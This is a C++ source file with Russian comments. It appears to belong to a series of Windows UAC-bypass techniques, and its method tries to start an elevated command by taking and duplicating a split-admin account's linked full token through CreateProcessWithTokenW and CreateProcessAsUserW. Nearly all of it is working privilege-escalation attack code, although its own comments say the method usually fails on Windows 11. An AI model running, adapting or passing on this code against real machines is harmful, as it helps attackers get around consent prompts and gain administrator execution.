// 02_linkedtoken — повышение дублированием связанного полного токена
//
// Ничего не пишет в реестр и не общается с AppInfo, поэтому не «выгорает»
// в сессии так, как ICMLuaUtil. Но на большинстве сборок Win11 фильтрованный
// токен split-админа не содержит SeImpersonatePrivilege / SeAssignPrimaryToken,
// и CreateProcessWithTokenW возвращает 1314 (ERROR_PRIVILEGE_NOT_HELD), а
// CreateProcessAsUser — 1346 (ERROR_BAD_IMPERSONATION_LEVEL).
//
// Сборка: build.cmd
// Использование: linkedtoken.exe "whoami /groups"

#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <io.h>
#include <fcntl.h>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "advapi32.lib")

static bool isElevated(HANDLE tok)
{
    TOKEN_ELEVATION e{};
    DWORD sz = sizeof(e);
    return GetTokenInformation(tok, TokenElevation, &e, sz, &sz) && e.TokenIsElevated;
}

static int fail(const wchar_t *what, DWORD err, const wchar_t *hint)
{
    wprintf(L"[-] %ls: %lu (0x%08lX)\n", what, err, err);
    if (hint) wprintf(L"    %ls\n", hint);
    return 1;
}

int wmain(int argc, wchar_t **argv)
{
    SetConsoleOutputCP(CP_UTF8);
    _setmode(_fileno(stdout), _O_U8TEXT);
    std::wstring cmd;
    for (int i = 1; i < argc; ++i)
    {
        if (!cmd.empty()) cmd += L' ';
        cmd += argv[i];
    }
    if (cmd.empty())
        cmd = L"C:\\Windows\\System32\\cmd.exe";

    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_DUPLICATE, &tok))
        return fail(L"OpenProcessToken", GetLastError(), nullptr);

    TOKEN_LINKED_TOKEN lt{};
    DWORD rl = 0;
    if (!GetTokenInformation(tok, TokenLinkedToken, &lt, sizeof(lt), &rl))
    {
        DWORD err = GetLastError();
        CloseHandle(tok);
        return fail(L"TokenLinkedToken", err,
                    L"Нет связанного полного токена: процесс уже повышен или учётка не администратор.");
    }
    CloseHandle(tok);

    HANDLE linked = lt.LinkedToken;
    if (!linked)
        return fail(L"LinkedToken", 0, L"Пустой связанный токен.");

    if (!isElevated(linked))
    {
        CloseHandle(linked);
        return fail(L"LinkedToken", 0, L"Связанный токен не повышен.");
    }
    wprintf(L"[*] связанный токен получен и повышен\n");

    // Пробуем создать процесс напрямую связанным токеном.
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_SHOWNORMAL;
    si.lpDesktop = const_cast<LPWSTR>(L"WinSta0\\Default");
    PROCESS_INFORMATION pi{};

    std::wstring cl = L"cmd.exe /c " + cmd;
    std::vector<wchar_t> buf(cl.begin(), cl.end());
    buf.push_back(0);

    wprintf(L"[*] CreateProcessWithTokenW...\n");
    BOOL ok = CreateProcessWithTokenW(linked, LOGON_WITH_PROFILE, nullptr, buf.data(),
                                      CREATE_UNICODE_ENVIRONMENT | CREATE_NEW_CONSOLE,
                                      nullptr, L"C:\\Windows\\System32", &si, &pi);
    DWORD err1 = ok ? 0 : GetLastError();
    if (ok)
    {
        wprintf(L"[+] OK, pid=%lu\n", pi.dwProcessId);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        CloseHandle(linked);
        return 0;
    }
    wprintf(L"[-] CreateProcessWithTokenW: %lu (0x%08lX)\n", err1, err1);

    // Второй путь: DuplicateTokenEx + CreateProcessAsUser.
    HANDLE dup = nullptr;
    if (DuplicateTokenEx(linked, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY,
                         nullptr, SecurityImpersonation, TokenPrimary, &dup))
    {
        wprintf(L"[*] CreateProcessAsUser...\n");
        ok = CreateProcessAsUserW(dup, nullptr, buf.data(), nullptr, nullptr, FALSE,
                                  CREATE_UNICODE_ENVIRONMENT | CREATE_NEW_CONSOLE,
                                  nullptr, L"C:\\Windows\\System32", &si, &pi);
        DWORD err2 = ok ? 0 : GetLastError();
        CloseHandle(dup);
        if (ok)
        {
            wprintf(L"[+] OK, pid=%lu\n", pi.dwProcessId);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            CloseHandle(linked);
            return 0;
        }
        wprintf(L"[-] CreateProcessAsUser: %lu (0x%08lX)\n", err2, err2);
    }

    CloseHandle(linked);
    wprintf(L"[-] метод недоступен на этой сборке.\n");
    wprintf(L"    1314 = не хватает SeImpersonate/SeAssignPrimaryToken\n");
    wprintf(L"    1346 = неверный уровень имперсонации\n");
    return 1;
}
